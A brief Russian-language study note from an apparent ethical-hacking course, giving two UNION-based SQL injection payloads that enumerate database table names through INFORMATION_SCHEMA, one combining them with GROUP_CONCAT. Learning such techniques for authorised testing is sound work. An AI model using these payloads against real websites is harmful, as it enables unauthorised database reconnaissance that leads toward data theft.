---
tags:
  - pentest
  - cybersecurity
  - web
date: 2026-01-10
link: "[[00 MOC Stepik - Белый хакер]]"
---
---
# 📋 Вывод списка таблиц
---

`-1 UNION SELECT 1,2,3,4,TABLE_NAME,6,7,8 FROM INFORMATION_SCHEMA.tables -- -`

- 🗄 **FROM INFORMATION_SCHEMA.tables** — выводит названия таблиц, содержащихся в базе.

---
# 🔗 Группировка таблиц
---

`-1 UNION SELECT 1,2,3,4,GROUP_CONCAT(TABLE_NAME, '-'),6,7,8 FROM INFORMATION_SCHEMA.tables -- -`

- 📎 **GROUP_CONCAT(TABLE_NAME, '-')** — объединяет все имена таблиц в одну строку.
- 
---

